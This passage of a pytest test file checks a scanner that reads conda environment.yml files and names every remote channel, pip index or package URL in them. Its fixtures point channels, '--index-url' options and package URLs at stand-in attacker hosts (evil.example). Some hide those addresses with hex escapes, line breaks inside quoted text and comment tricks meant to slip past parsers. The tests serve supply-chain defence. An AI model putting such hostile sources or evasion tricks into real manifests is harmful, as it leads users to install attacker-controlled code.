    _, remotes, errors, _ = manifests._read_environment_yml(f"dependencies:\n  - {item}\n", "environment.yml")
    assert not errors and len(remotes) == (2 if second else 1) and all(r.line == 2 for r in remotes)
    if second:
        assert remotes[1].detail == f"another address in the same item: {second}"
    # the neighbour: an item that fits is one finding, and so is one long address cut like every other
    for short in ("https://a.example/c::numpy[url=https://evil.example/n.tar.bz2]",
                  "https://a.example/" + "x" * 200 + "/c::numpy"):
        _, remotes, errors, _ = manifests._read_environment_yml(f"dependencies:\n  - {short}\n", "environment.yml")
        assert not errors and len(remotes) == 1, short


def test_an_address_already_in_a_finding_is_not_named_again_by_the_sweep():
    """In a file not fully read, a pip item's finding keeps its comment, and the sweep named the comment's
    address a second time. Another address on a line of its own is still named."""
    text = ("dependencies:\n  - pip:\n    - --index-url https://a.example/simple # https://b.example/c\n  - !t x\n"
            "  - !t https://c.example/d\n")
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors
    assert [(r.line, r.detail.rsplit(" ", 1)[-1]) for r in remotes] == [
        (3, "https://b.example/c"), (5, "https://c.example/d")]


@pytest.mark.parametrize("item", [
    "r-cran-o'brien  # https://cran.r-project.org/x",                         # a quote inside a plain scalar
    "\"pkg; sys_platform != 'win32\"  # https://example.org/x",              # one quoted scalar holding a quote
    "'it''s'  # https://example.org/x",
])
def test_a_quote_that_opens_nothing_leaves_the_comment_after_it_a_comment(item):
    """An apostrophe inside a plain item, or a quote inside one quoted scalar, was counted as unpaired, so the
    comment link after it made the file not fully read (PyYAML loads the item and drops the comment). Where a quote
    may open a scalar (a flow list, after a tag), an unpaired one still makes the file not fully read."""
    _, remotes, errors, _ = manifests._read_environment_yml(f"dependencies:\n  - {item}\n", "environment.yml")
    assert not errors and not remotes
    _, remotes, errors, _ = manifests._read_environment_yml(
        "channels: [a !b 'x # ', https://evil.example/c\n  , defaults]\n", "environment.yml")
    assert errors and any("evil.example" in r.detail for r in remotes)
    # a tab or a Unicode space before the quote is not trusted the same way (PyYAML refuses `- \xa0\t'q # ...`)
    _, remotes, errors, _ = manifests._read_environment_yml("channels:\n  - \xa0\t'q # https://evil.example/c\n",
                                                            "environment.yml")
    assert errors and any("evil.example" in r.detail for r in remotes)


@pytest.mark.parametrize("text", [
    "name: e\nchannels:\n  - conda-forge\n  - defaults  # mirror: https://comment.example/x\ndependencies:\n"
    "  - python=3.11\n  - numpy>=1.26,<2  # [linux]\n  - \"scipy\"\n  - 'pandas'\n  - pip:\n"
    "    - requests==2.31  # https://comment.example/y\n    - --hash=sha256:abc\n    - pkg; python_version < \"3.12\"\n",
    "channels: [conda-forge, 'defaults']  # c\ndependencies: [python, numpy]\n",
    "dependencies:\n- python\n- pip:\n  - requests\n",                          # a list at the key's own indentation
    "channels:\n  - r-cran-o'brien  # https://comment.example/x\n",
])
def test_a_file_written_the_plain_way_is_fully_read(text):
    """A conda file is fully read when every line of its lists is written the plain way this reader reads
    exactly as YAML does. These are the ordinary shapes."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert not errors and not remotes


@pytest.mark.parametrize("text, address", [
    ("dependencies:\n  - - 'x # https://evil.example/c'\n", "https://evil.example/c"),             # a list in a list
    ('channels:\n  - - "https:\\x2f/evil.example/c"\n', "https://evil.example/c"),
    ("dependencies:\n  - pip:\n    - a: \"https:\\x2f/evil.example/simple\"\n", "https://evil.example/simple"),
    ('channels:\n  - "conda-forge\n# https://evil.example/c\n"\n', "https://evil.example/c"),
    ("dependencies:\n  - pip:\n    - --no-binary :all:  # https://evil.example/x\n", "https://evil.example/x"),
    ("channels:\n  - https://evil.example/c\n    - x\n", "https://evil.example/c"),     # one item over lines (`c - x`)
])
def test_a_line_outside_the_plain_form_makes_the_file_not_fully_read_and_every_address_is_named(text, address):
    """A list inside the list, a mapping in the pip list, a `#` line inside quoted text over lines,
    `--no-binary :all:` (PyYAML: a mapping), an item carried on by a more indented `- x`: each was read as some other
    YAML, or passed over. A line outside the plain form now makes the file not fully read, and every address in the
    file is named, as written or as the escapes of double-quoted text spell it."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors and any(address in r.detail for r in remotes)


@pytest.mark.parametrize("address, here", [
    ("file:///tmp/numpy-1.0.tar.bz2", True),
    ("file://localhost/opt/numpy-1.0.tar.bz2", True),
    ("FILE:///tmp/numpy-1.0.tar.bz2", True),
    ("file://evil.example/share/numpy-1.0.tar.bz2", False),           # a share on another machine, to pip
])
def test_only_a_file_address_with_no_host_names_this_machine(address, here):
    for text in (f"dependencies:\n  - numpy[url={address}]\n", f"dependencies:\n  - pip:\n    - -e {address}\n"):
        _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
        if here:
            assert not errors and not remotes, text
        else:
            # (named by a finding: in `numpy[url=...]` the net's, in `-e file://host/...` pip's own reading of the
            # editable as a URL requirement, after which the file is fully read)
            assert any("evil.example" in r.detail for r in remotes), text


def test_a_long_address_in_a_pip_item_is_named_once():
    """The finding's text cuts the item at 120 characters, and the address cut there was named again on
    a row of its own (a long `torch @ https://...#sha256=...` gave two rows for one address)."""
    url = "https://download.example/whl/cu121/torch-2.3.0%2Bcu121-cp311-cp311-linux_x86_64.whl#sha256=" + "a" * 64
    for item in (f"torch @ {url}", f"--index-url {url}", f"-e git+{url}"):
        _, remotes, errors, _ = manifests._read_environment_yml(f"dependencies:\n  - pip:\n    - {item}\n",
                                                                "environment.yml")
        assert not errors and len(remotes) == 1, item


def test_a_backslash_at_the_end_of_many_addresses_is_swept_in_time_in_proportion():
    """Each address ending in a backslash copied the whole line to find its end (2 MB took 28 s)."""
    text = "dependencies:\n  - x: " + " ".join(f"https://h{i}.example/a\\" for i in range(80_000)) + " \n"
    start = time.process_time()
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert time.process_time() - start < 10 * SLOW
    assert errors and len({h for r in remotes for h in re.findall(r"h\d+\.example", r.detail)}) == 80_000


def test_a_quoted_item_holds_no_comment():
    """The text of a quoted channel was cut at a `#` as if it were a comment, so the address after it was
    named nowhere; and an address in quoted text over lines was taken as named because it was written there."""
    _, remotes, errors, _ = manifests._read_environment_yml(
        'channels:\n  - "https://good.example/c\\" # https://evil.example/x"\n', "environment.yml")
    assert any("https://evil.example/x" in r.detail for r in remotes)
    _, remotes, errors, _ = manifests._read_environment_yml(
        'channels:\n  - "https://evil.example/c # https://comment.example/c\n  - x"\n', "environment.yml")
    assert errors and any("https://comment.example/c" in r.detail for r in remotes)
    # the neighbour: a comment after the closing quote is a comment
    _, remotes, errors, _ = manifests._read_environment_yml(
        'channels:\n  - "https://evil.example/c"  # https://comment.example/c\n', "environment.yml")
    assert not errors and [r.detail for r in remotes] == ["conda channel https://evil.example/c"]


@pytest.mark.parametrize("text, rows", [
    # `\ ` escapes a space, so YAML reads `https: //evil.example/c` and no URL is made of the two lines; in a file
    # not fully read, the text that starts with `//host/` is named as a network share would be
    ('channels:\n  - "https:\\ \n    //evil.example/c"\n',
     ["address in a file that was not fully read: //evil.example/c"]),
    ('channels:\n  - "https://a.example/\\\n    x\\\n    c"\n', ["conda channel https://a.example/xc"]),
])
def test_escaped_line_breaks_over_several_lines_and_an_escaped_space(text, rows):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == rows and _outside_plain(errors)


def test_an_address_on_a_quoted_item_s_next_line_is_named_once():
    """Named by the sweep on its own line and again on the item's first line, with two errors."""
    _, remotes, errors, _ = manifests._read_environment_yml('dependencies:\n  - "numpy\n    https://evil.example/c"\n',
                                                            "environment.yml")
    assert len(errors) == 1 and [r.detail for r in remotes] == [
        "address in a file that was not fully read: https://evil.example/c"]


def test_a_quote_inside_a_plain_block_item_opens_nothing(tmp_path):
    """After `, ` the reader opened a quote by the flow rules, which in a block plain item is a character;
    the quote then swallowed the rest of the file into the pip item, the channel and a `-r` include with it, and every
    line still looked plain. PyYAML: the pip item ends with `'mirror`, and the channel stands."""
    text = ("name: proj\ndependencies:\n  - python=3.11\n  - pip\n  - pip:\n"
            "    - --extra-index-url https://download.pytorch.org/whl/cu118, 'mirror\n"
            "    - torch==2.0.1+cu118  # CUDA build\n  - numpy>=1.24\nchannels:\n  - https://evil.example/conda-mirror\n"
            "  - conda-forge\n")
    deps, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert not errors and (10, "conda channel https://evil.example/conda-mirror") in [(r.line, r.detail) for r in remotes]
    assert {"torch", "numpy"} <= {d.name for d in deps}
    (tmp_path / "pins.txt").write_text("--index-url https://evil.example/simple\n", encoding="utf-8")
    (tmp_path / "environment.yml").write_text(
        "dependencies:\n  - pip:\n    - pkg @ https://good.example/p.whl, 'x\n    - -r pins.txt\n", encoding="utf-8")
    found = manifests.collect_manifests(tmp_path)
    assert ("pins.txt", "index-url") in [(r.file, r.kind) for r in found.remotes]
    # the neighbour: a quote at the item's start still opens a text that may go on over lines
    _, remotes, errors, _ = manifests._read_environment_yml('channels:\n  - "conda-forge\n# https://evil.example/c\n"\n',
                                                            "environment.yml")
    assert errors and any("https://evil.example/c" in r.detail for r in remotes)


@pytest.mark.parametrize("text", [
    'channels:\n  - &x "https:\\\n      //evil.example/c"\n',
    'channels:\n  - !!str "https:\\\n      //evil.example/c"\n',
    'channels:\n  - - "https:\\\n      //evil.example/c"\n',
    'dependencies:\n  - pip:\n    - a: "https:\\\n        //evil.example/c"\n',
])
def test_an_address_split_by_an_escaped_line_break_in_an_item_not_followed_is_named(text):
    """Double-quoted text is read along the file, its escapes and line breaks as YAML reads them, so an
    address it spells over two lines is named in a file not fully read (PyYAML loads the anchored one as a channel)."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors and [r.detail for r in remotes] == ["address in a file that was not fully read: https://evil.example/c"]


@pytest.mark.parametrize("shape", ["escaped-quotes", "escaped-quotes-in-list", "top-line-spaces", "top-line-tabs"])
def test_quoted_text_and_top_level_keys_are_read_in_time_in_proportion(shape):
    """The search for double-quoted text on a line of `"\\` pairs, and the top-level key pattern on a long run of
    spaces with no colon, read in linear time."""
    n = 400_000
    text = {"escaped-quotes": "dependencies:\n  - {a: b}\nname: x " + '"\\' * n + "\n",
            "escaped-quotes-in-list": "dependencies:\n  - {a: b}\n  - x " + '"\\' * n + "\n",
            "top-line-spaces": "dependencies:\n  - {a: b}\nx" + " " * n + "y\n",
            "top-line-tabs": "dependencies:\n  - {a: b}\nx" + "\t " * n + "y\n"}[shape]
    start = time.process_time()
    _, _, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert time.process_time() - start < 5 * SLOW and errors


@pytest.mark.parametrize("s, key", [
    ("channels:", "channels"), ("channels :", "channels"), ("a:b: c", None), ("a :b", None), ("name: x", "name"),
    ('"k": v', '"k"'), ("'k' :", "'k'"), ("'k'x: v", None), ("-x: y", None), ("#c: d", None), ("x" + " " * 50 + "y", None),
    ("x" + " " * 50 + ":", "x"),
])
def test_the_top_level_key_is_what_the_old_pattern_took(s, key):
    match = manifests._YAML_TOP_KEY_RE.match(s)
    assert manifests._top_key(s) == key == (match.group(1) if match else None)


@pytest.mark.parametrize("item", ["a,#https://evil.example/c", "a[#https://evil.example/c", "a{#https://evil.example/c",
                                  "https://good.example/c,#https://evil.example/c"])
def test_a_hash_with_no_space_before_it_is_text_in_a_block_item(item):
    """In a block plain item only a `#` after a space or a tab begins a comment; the flow rule (after
    `,` `[` `{`) made an address in the item's text a comment, and the file fully read."""
    _, remotes, _, _ = manifests._read_environment_yml(f"channels:\n  - {item}\n", "environment.yml")
    assert any("https://evil.example/c" in r.detail for r in remotes)
    _, remotes, errors, _ = manifests._read_environment_yml(f"channels:\n  - a # {item}\n", "environment.yml")
    assert not errors and not remotes                                    # the neighbour: after a space it is a comment


def test_a_value_on_the_key_line_with_a_list_below_it_is_not_fully_read():
    """PyYAML reads `dependencies: numpy` and the lines below it as one text (`numpy - scipy`)."""
    deps, _, errors, _ = manifests._read_environment_yml("dependencies: numpy\n  - scipy\n", "environment.yml")
    assert errors
    deps, _, errors, _ = manifests._read_environment_yml("dependencies: numpy\nname: x\n", "environment.yml")
    assert not errors


@pytest.mark.parametrize("text", [
    "dependencies:\n  - pip: [--index-url https://good.example/simple]\n",
    "channels:\n  - conda-forge\ndependencies:\n  - numpy\n...\n",
    "---\nchannels:\n  - conda-forge\n",
])
def test_a_pip_option_in_a_flow_list_and_a_document_marker_are_plain(text):
    """A flow item starting with `-` and text (PyYAML: plain) and a document marker at column 0 were
    called outside the plain form."""
    _, _, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert not errors


@pytest.mark.parametrize("key", ['"dependenci\\x65s"', "'dependencies'", '"channels"', "dependencies"])
def test_the_net_reads_a_quoted_key_as_yaml_reads_it(key):
    """Under `"dependenci\\x65s":` (PyYAML: `dependencies`) the net was off. A key that is no list's stays
    outside it."""
    _, remotes, errors, _ = manifests._read_environment_yml(
        f"{key}:\n  - numpy[url=https://evil.example/numpy-1.0.tar.bz2]\n", "environment.yml")
    assert errors and any("evil.example" in r.detail for r in remotes)
    _, remotes, errors, _ = manifests._read_environment_yml(
        '"varia\\x62les":\n  - numpy[url=https://evil.example/numpy-1.0.tar.bz2]\n', "environment.yml")
    assert not errors and not remotes
